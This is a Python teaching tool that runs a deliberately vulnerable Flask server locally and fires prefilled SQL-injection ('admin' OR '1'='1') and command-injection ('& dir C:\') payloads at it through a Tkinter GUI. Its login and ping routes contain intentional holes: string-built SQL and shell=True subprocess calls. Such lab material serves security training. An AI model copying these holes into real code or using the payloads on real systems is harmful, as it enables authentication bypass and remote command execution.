# --- Vulnerable Flask Web Application with Hacker GUI (app_gui.py) ---
import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox, font
import threading
import sqlite3
import subprocess
from flask import Flask, request
import requests
import time
import logging
import os

# Suppress Flask logging to prevent conflicts
log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR)
os.environ['WERKZEUG_RUN_MAIN'] = 'true'

class VulnerableWebAppGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("◉ PENETRATION TESTING SUITE ◉ - Vulnerability Research Lab")
        self.root.geometry("1000x700")
        self.root.configure(bg='#0c0c0c')
        
        # Configure dark hacker theme
        self.setup_hacker_theme()
        
        self.app = Flask(__name__)
        self.server_thread = None
        self.server_running = False
        
        self.setup_gui()
        self.setup_flask_routes()
        self.init_database()
        
    def setup_hacker_theme(self):
        # Dark hacker color scheme
        self.colors = {
            'bg': '#0c0c0c',           # Deep black background
            'panel_bg': '#1a1a1a',     # Dark panel background
            'accent': '#00ff00',        # Matrix green
            'warning': '#ff0040',       # Neon red
            'info': '#00ffff',          # Cyan
            'text': '#d4d4d4',          # Light gray text
            'button_bg': '#2d2d2d',     # Dark button
            'entry_bg': '#1e1e1e',      # Dark entry
            'success': '#39ff14',       # Bright green
            'error': '#ff073a'          # Bright red
        }
        
        # Configure style with error handling
        try:
            style = ttk.Style()
            style.theme_use('clam')
            
            # Basic safe styles that work across all platforms
            style.configure('TFrame', background=self.colors['bg'])
            style.configure('TLabel', background=self.colors['bg'], foreground=self.colors['text'], 
                           font=('Consolas', 10))
            style.configure('TButton', font=('Consolas', 9, 'bold'))
            style.configure('TEntry', fieldbackground=self.colors['entry_bg'], foreground=self.colors['text'],
                           font=('Consolas', 9))
            
            # Configure LabelFrame with basic styling
            style.configure('TLabelframe', background=self.colors['bg'])
            style.configure('TLabelframe.Label', background=self.colors['bg'], foreground=self.colors['accent'],
                           font=('Consolas', 11, 'bold'))
                           
        except Exception as e:
            print(f"Style configuration warning: {e}")
            # Fallback - continue without custom styling
        
    def setup_gui(self):
        # Main frame with basic styling
        main_frame = ttk.Frame(self.root, padding="15")
        main_frame.configure(style='TFrame')
        main_frame.grid(row=0, column=0, sticky=(tk.W, tk.E, tk.N, tk.S))
        
        # ASCII Art Header
        header_frame = ttk.Frame(main_frame)
        header_frame.grid(row=0, column=0, columnspan=2, pady=(0, 20))
        
        ascii_art = """
╔══════════════════════════════════════════════════════════════════════════════════╗
║  ██████╗ ███████╗███╗   ██╗    ████████╗███████╗███████╗████████╗██╗███╗   ██╗ ║
║  ██╔══██╗██╔════╝████╗  ██║    ╚══██╔══╝██╔════╝██╔════╝╚══██╔══╝██║████╗  ██║ ║
║  ██████╔╝█████╗  ██╔██╗ ██║       ██║   █████╗  ███████╗   ██║   ██║██╔██╗ ██║ ║
║  ██╔═══╝ ██╔══╝  ██║╚██╗██║       ██║   ██╔══╝  ╚════██║   ██║   ██║██║╚██╗██║ ║
║  ██║     ███████╗██║ ╚████║       ██║   ███████╗███████║   ██║   ██║██║ ╚████║ ║
║  ╚═╝     ╚══════╝╚═╝  ╚═══╝       ╚═╝   ╚══════╝╚══════╝   ╚═╝   ╚═╝╚═╝  ╚═══╝ ║
║                          [ VULNERABILITY RESEARCH LAB Badre Alam ]                         ║
╚══════════════════════════════════════════════════════════════════════════════════╝
        """
        
        ascii_label = tk.Label(header_frame, text=ascii_art, 
                               bg=self.colors['bg'], fg=self.colors['accent'],
                               font=('Consolas', 8, 'bold'))
        ascii_label.grid(row=0, column=0)
        
        # Warning banner
        warning_frame = ttk.Frame(main_frame)
        warning_frame.grid(row=1, column=0, columnspan=2, pady=(0, 15))
        
        warning_text = "⚠️  AUTHORIZED PERSONNEL ONLY - VULNERABILITY TESTING IN PROGRESS  ⚠️"
        warning_label = tk.Label(warning_frame, text=warning_text, 
                                bg=self.colors['warning'], fg='white',
                                font=('Consolas', 10, 'bold'))
        warning_label.grid(row=0, column=0, sticky=(tk.W, tk.E))
        
        # Server control frame 
        control_frame = ttk.LabelFrame(main_frame, text="🔧 TARGET SERVER CONTROL", 
                                      padding="15")
        control_frame.grid(row=2, column=0, columnspan=2, sticky=(tk.W, tk.E), pady=(0, 15))
        
        button_frame = ttk.Frame(control_frame)
        button_frame.grid(row=0, column=0, columnspan=3)
        
        self.start_button = tk.Button(button_frame, text="▶ DEPLOY SERVER", 
                                     command=self.start_server, 
                                     bg=self.colors['success'], fg='black',
                                     font=('Consolas', 9, 'bold'))
        self.start_button.grid(row=0, column=0, padx=(0, 15))
        
        self.stop_button = tk.Button(button_frame, text="⏹ TERMINATE", 
                                    command=self.stop_server, state="disabled",
                                    bg=self.colors['warning'], fg='white',
                                    font=('Consolas', 9, 'bold'))
        self.stop_button.grid(row=0, column=1, padx=(0, 15))
        
        self.status_label = tk.Label(button_frame, text="STATUS: OFFLINE", 
                                    bg=self.colors['bg'], fg=self.colors['error'],
                                    font=('Consolas', 10, 'bold'))
        self.status_label.grid(row=0, column=2, padx=(20, 0))
        
        # Connection info
        info_frame = ttk.Frame(control_frame)
        info_frame.grid(row=1, column=0, columnspan=3, pady=(10, 0))
        
        tk.Label(info_frame, text="TARGET: http://127.0.0.1:5000", 
                bg=self.colors['bg'], fg=self.colors['info'],
                font=('Consolas', 10)).grid(row=0, column=0, sticky=tk.W)
        tk.Label(info_frame, text="PROTOCOL: HTTP | VULNERABILITIES: SQL-I, CMD-I", 
                bg=self.colors['bg'], fg=self.colors['info'],
                font=('Consolas', 10)).grid(row=1, column=0, sticky=tk.W)
        
        # Exploit testing frame
        test_frame = ttk.LabelFrame(main_frame, text="⚔️ EXPLOITATION MODULES", 
                                   padding="15")
        test_frame.grid(row=3, column=0, columnspan=2, sticky=(tk.W, tk.E), pady=(0, 15))
        
        # SQL Injection exploit
        sql_header = tk.Label(test_frame, text="[1] SQL INJECTION ATTACK", 
                             bg=self.colors['bg'], fg=self.colors['accent'],
                             font=('Consolas', 11, 'bold'))
        sql_header.grid(row=0, column=0, sticky=tk.W, pady=(0, 5))
        
        sql_frame = ttk.Frame(test_frame)
        sql_frame.grid(row=1, column=0, columnspan=2, sticky=(tk.W, tk.E), pady=5)
        
        tk.Label(sql_frame, text="PAYLOAD_USER:", 
                bg=self.colors['bg'], fg=self.colors['text'],
                font=('Consolas', 9, 'bold')).grid(row=0, column=0, sticky=tk.W)
        self.username_entry = tk.Entry(sql_frame, width=25, 
                                      bg=self.colors['entry_bg'], fg=self.colors['text'],
                                      font=('Consolas', 9), insertbackground=self.colors['accent'])
        self.username_entry.grid(row=0, column=1, padx=5)
        self.username_entry.insert(0, "admin' OR '1'='1")
        
        tk.Label(sql_frame, text="PAYLOAD_PASS:", 
                bg=self.colors['bg'], fg=self.colors['text'],
                font=('Consolas', 9, 'bold')).grid(row=0, column=2, sticky=tk.W, padx=(15, 0))
        self.password_entry = tk.Entry(sql_frame, width=25,
                                      bg=self.colors['entry_bg'], fg=self.colors['text'],
                                      font=('Consolas', 9), insertbackground=self.colors['accent'])
        self.password_entry.grid(row=0, column=3, padx=5)
        self.password_entry.insert(0, "any_password")
        
        self.test_sql_button = tk.Button(sql_frame, text="🚀 EXECUTE SQL-I", 
                                        command=self.test_sql_injection,
                                        bg=self.colors['warning'], fg='white',
                                        font=('Consolas', 9, 'bold'))
        self.test_sql_button.grid(row=0, column=4, padx=(15, 0))
        
        # Command Injection exploit
        tk.Label(test_frame, text="[2] COMMAND INJECTION ATTACK", 
                bg=self.colors['bg'], fg=self.colors['accent'],
                font=('Consolas', 11, 'bold')).grid(row=2, column=0, sticky=tk.W, pady=(15, 5))
        
        cmd_frame = ttk.Frame(test_frame)
        cmd_frame.grid(row=3, column=0, columnspan=2, sticky=(tk.W, tk.E), pady=5)
        
        tk.Label(cmd_frame, text="PAYLOAD_HOST:", 
                bg=self.colors['bg'], fg=self.colors['text'],
                font=('Consolas', 9, 'bold')).grid(row=0, column=0, sticky=tk.W)
        self.host_entry = tk.Entry(cmd_frame, width=40,
                                  bg=self.colors['entry_bg'], fg=self.colors['text'],
                                  font=('Consolas', 9), insertbackground=self.colors['accent'])
        self.host_entry.grid(row=0, column=1, padx=5)
        self.host_entry.insert(0, "example.com & dir C:\\")
        
        self.test_cmd_button = tk.Button(cmd_frame, text="🚀 EXECUTE CMD-I", 
                                        command=self.test_command_injection,
                                        bg=self.colors['warning'], fg='white',
                                        font=('Consolas', 9, 'bold'))
        self.test_cmd_button.grid(row=0, column=2, padx=(15, 0))
        
        # Terminal output frame
        results_frame = ttk.LabelFrame(main_frame, text="📡 EXPLOITATION TERMINAL", 
                                      padding="15")
        results_frame.grid(row=4, column=0, columnspan=2, sticky=(tk.W, tk.E, tk.N, tk.S), pady=(0, 15))
        
        # Create terminal-style text widget
        self.results_text = tk.Text(results_frame, height=18, width=100,
                                   bg=self.colors['entry_bg'], fg=self.colors['text'],
                                   font=('Consolas', 9), insertbackground=self.colors['accent'],
                                   selectbackground=self.colors['accent'], selectforeground='black',
                                   wrap=tk.WORD, relief='solid', borderwidth=1)
        
        # Add scrollbar
        scrollbar = tk.Scrollbar(results_frame, command=self.results_text.yview,
                                bg=self.colors['button_bg'], troughcolor=self.colors['bg'])
        self.results_text.config(yscrollcommand=scrollbar.set)
        
        self.results_text.grid(row=0, column=0, sticky=(tk.W, tk.E, tk.N, tk.S))
        scrollbar.grid(row=0, column=1, sticky=(tk.N, tk.S))
        
        # Configure text tags for colored output
        self.results_text.tag_configure("success", foreground=self.colors['success'])
        self.results_text.tag_configure("error", foreground=self.colors['error'])
        self.results_text.tag_configure("warning", foreground=self.colors['warning'])
        self.results_text.tag_configure("info", foreground=self.colors['info'])
        self.results_text.tag_configure("accent", foreground=self.colors['accent'])
        
        # Add initial terminal message
        self.log_message("═══════════════════════════════════════════════", "accent")
        self.log_message("    PENETRATION TESTING TERMINAL INITIALIZED", "accent")
        self.log_message("═══════════════════════════════════════════════", "accent")
        self.log_message("⚠️  WARNING: AUTHORIZED TESTING ONLY", "warning")
        self.log_message("🎯 Ready for vulnerability exploitation...", "info")
        self.log_message("")
        
        # Configure grid weights for responsive design
        self.root.columnconfigure(0, weight=1)
        self.root.rowconfigure(0, weight=1)
        main_frame.columnconfigure(0, weight=1)
        main_frame.rowconfigure(4, weight=1)
        results_frame.columnconfigure(0, weight=1)
        results_frame.rowconfigure(0, weight=1)
        warning_frame.columnconfigure(0, weight=1)
        
    def setup_flask_routes(self):
        @self.app.route('/login', methods=['GET', 'POST'])
        def login():
            if request.method == 'POST':
                username = request.form.get('username')
                password = request.form.get('password')
                
                # !!! VULNERABLE TO SQL INJECTION !!!
                conn = sqlite3.connect('users.db')
                cursor = conn.cursor()
                query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
                
                self.log_message(f"[SQL-QUERY] {query}", "info")
                
                try:
                    cursor.execute(query)
                    user = cursor.fetchone()
                    if user:
                        return f"Login Successful! Welcome, {user[0]}"
                    else:
                        return "Invalid credentials."
                except sqlite3.Error as e:
                    return f"Database error: {e}"
                finally:
                    conn.close()
            return '''
                <form method="post">
                    Username: <input type="text" name="username"><br>
                    Password: <input type="password" name="password"><br>
                    <input type="submit" value="Login">
                </form>
            '''
        
        @self.app.route('/ping', methods=['GET'])
        def ping():
            host = request.args.get('host')
            if host:
                # !!! VULNERABLE TO COMMAND INJECTION !!!
                command = f"ping -n 4 {host}"
                
                self.log_message(f"[CMD-EXEC] {command}", "info")
                
                try:
                    output = subprocess.check_output(command, shell=True, text=True)
                    return f"<pre>{output}</pre>"
                except subprocess.CalledProcessError as e:
                    return f"Error executing command: {e}"
            return "Enter a host to ping: /ping?host=example.com"
    
    def init_database(self):
        conn = sqlite3.connect('users.db')
        cursor = conn.cursor()
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS users (
                username TEXT PRIMARY KEY,
                password TEXT
            )
        ''')
        cursor.execute("INSERT OR IGNORE INTO users (username, password) VALUES ('admin', 'password123')")
        conn.commit()
        conn.close()
        
    def start_server(self):
        if not self.server_running:
            self.server_thread = threading.Thread(target=self.run_server, daemon=True)
            self.server_thread.start()
            self.server_running = True
            
            self.start_button.config(state="disabled")
            self.stop_button.config(state="normal")
            self.status_label.config(text="STATUS: ONLINE", fg=self.colors['success'])
            
            self.log_message("🚀 TARGET SERVER DEPLOYED", "success")
            self.log_message("📡 Listening on http://127.0.0.1:5000", "info")
            self.log_message("⚔️  Server is ready for exploitation", "accent")
            
    def stop_server(self):
        if self.server_running:
            self.server_running = False
            
            self.start_button.config(state="normal")
            self.stop_button.config(state="disabled")
            self.status_label.config(text="STATUS: OFFLINE", fg=self.colors['error'])
            
            self.log_message("⏹ SERVER TERMINATED", "error")
            self.log_message("🔒 Target connection closed", "warning")
            
    def run_server(self):
        try:
            self.app.run(debug=False, port=5000, use_reloader=False)
        except Exception as e:
            self.log_message(f"💥 SERVER ERROR: {e}", "error")
            
    def test_sql_injection(self):
        if not self.server_running:
            messagebox.showwarning("⚠️ Connection Error", "Deploy target server first!")
            return
            
        username = self.username_entry.get()
        password = self.password_entry.get()
        
        self.log_message("═" * 60, "accent")
        self.log_message("🚀 LAUNCHING SQL INJECTION ATTACK", "warning")
        self.log_message("═" * 60, "accent")
        
        try:
            data = {"username": username, "password": password}
            response = requests.post("http://127.0.0.1:5000/login", data=data, timeout=5)
            
            self.log_message(f"[PAYLOAD] Username: {username}", "info")
            self.log_message(f"[PAYLOAD] Password: {password}", "info")
            self.log_message(f"[RESPONSE] Status: {response.status_code}", "info")
            self.log_message(f"[RESPONSE] Body: {response.text}", "info")
            
            if "Login Successful" in response.text:
                self.log_message("💀 SQL INJECTION SUCCESSFUL! 💀", "success")
                self.log_message("🎯 Authentication bypassed successfully", "success")
            else:
                self.log_message("❌ SQL INJECTION FAILED", "error")
                self.log_message("🛡️  Target appears secure", "warning")
                
        except requests.exceptions.RequestException as e:
            self.log_message(f"🔥 NETWORK ERROR: {e}", "error")
            
    def test_command_injection(self):
        if not self.server_running:
            messagebox.showwarning("⚠️ Connection Error", "Deploy target server first!")
            return
            
        host = self.host_entry.get()
        
        self.log_message("═" * 60, "accent")
        self.log_message("🚀 LAUNCHING COMMAND INJECTION ATTACK", "warning")
        self.log_message("═" * 60, "accent")
        
        try:
            params = {"host": host}
            response = requests.get("http://127.0.0.1:5000/ping", params=params, timeout=10)
            
            self.log_message(f"[PAYLOAD] Host: {host}", "info")
            self.log_message(f"[RESPONSE] Status: {response.status_code}", "info")
            self.log_message(f"[RESPONSE] Body: {response.text[:500]}...", "info")
            
            if "Directory of C:\\" in response.text:
                self.log_message("💀 COMMAND INJECTION SUCCESSFUL! 💀", "success")
                self.log_message("🎯 Remote command execution achieved", "success")
            else:
                self.log_message("❌ COMMAND INJECTION FAILED", "error")
                self.log_message("🛡️  Target appears secure", "warning")
                
        except requests.exceptions.RequestException as e:
            self.log_message(f"🔥 NETWORK ERROR: {e}", "error")
            
    def log_message(self, message, tag="default"):
        timestamp = time.strftime("%H:%M:%S")
        formatted_message = f"[{timestamp}] {message}\n"
        
        # Insert message with appropriate color tag
        self.results_text.insert(tk.END, formatted_message, tag)
        self.results_text.see(tk.END)
        self.root.update_idletasks()

if __name__ == '__main__':
    root = tk.Tk()
    app = VulnerableWebAppGUI(root)
    root.mainloop()
